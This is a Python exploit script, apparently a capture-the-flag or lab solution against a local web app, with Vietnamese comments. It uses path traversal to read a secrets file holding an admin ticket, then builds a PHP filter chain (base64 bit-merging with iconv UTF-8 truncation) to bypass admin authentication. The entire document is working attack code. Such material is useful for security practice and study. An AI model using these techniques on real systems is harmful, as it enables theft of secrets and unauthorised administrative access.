import requests
import base64
import subprocess
import sys

URL = "http://localhost:8000"
session = requests.Session()

# 1. Leak admin ticket
print("[*] Leaking admin ticket...")
res = session.get(f"{URL}/reports/download?file=../../secrets/admin_ticket.txt")
ticket = res.text.strip()
print(f"[+] Ticket leaked: {ticket}")

if len(ticket) != 12:
    print(f"[-] Lỗi: Chiều dài ticket là {len(ticket)}, bắt buộc phải là 12.")
    sys.exit(1)

# 2. THE HOLY GRAIL TRICK: UTF-8 Truncation via Base64 Bit-merging
b64_ticket = base64.b64encode(ticket.encode()).decode()

# Thêm '+A' vào đuôi để kết hợp với chữ 'G' của rác tạo ra byte cấm '\xf8'
target_payload = b64_ticket + "+A"

print(f"[*] Generating PHP Filter chain for Target: {target_payload}")

try:
    # Bắt buộc dùng cờ --rawbase64 để tool không tự ý chèn base64-decode
    output = subprocess.check_output(["python3", "php_filter_chain_generator.py", "--rawbase64", target_payload])
    base_chain = output.decode('utf-8', errors='ignore').strip().splitlines()[-1].strip()
except Exception as e:
    print(f"[-] Lỗi chạy php_filter_chain_generator: {e}")
    sys.exit(1)

# Giải mã Base64, sau đó dùng iconv UTF8.UTF8 chặn đứng và vứt bỏ rác ngay tại byte \xf8
magic_filters = "|convert.base64-decode|convert.iconv.UTF8.UTF8"

if "/resource=php://temp" in base_chain:
    filter_chain = base_chain.replace("/resource=php://temp", magic_filters + "/resource=php://temp")
else:
    print("[-] Error: Could not parse filter chain correctly.")
    sys.exit(1)

# 3. Bypass Admin authentication
print("[*] Bypassing admin authentication...")
res = session.post(f"{URL}/dashboard/integrations/import-reference", data={"ticket_ref": filter_chain})

if "Operator workspace enabled" in res.text:
    print("[+] Admin bypass successful! (WE DID IT!)")
else:
    print("[-] Admin bypass failed!")
    sys.exit(1)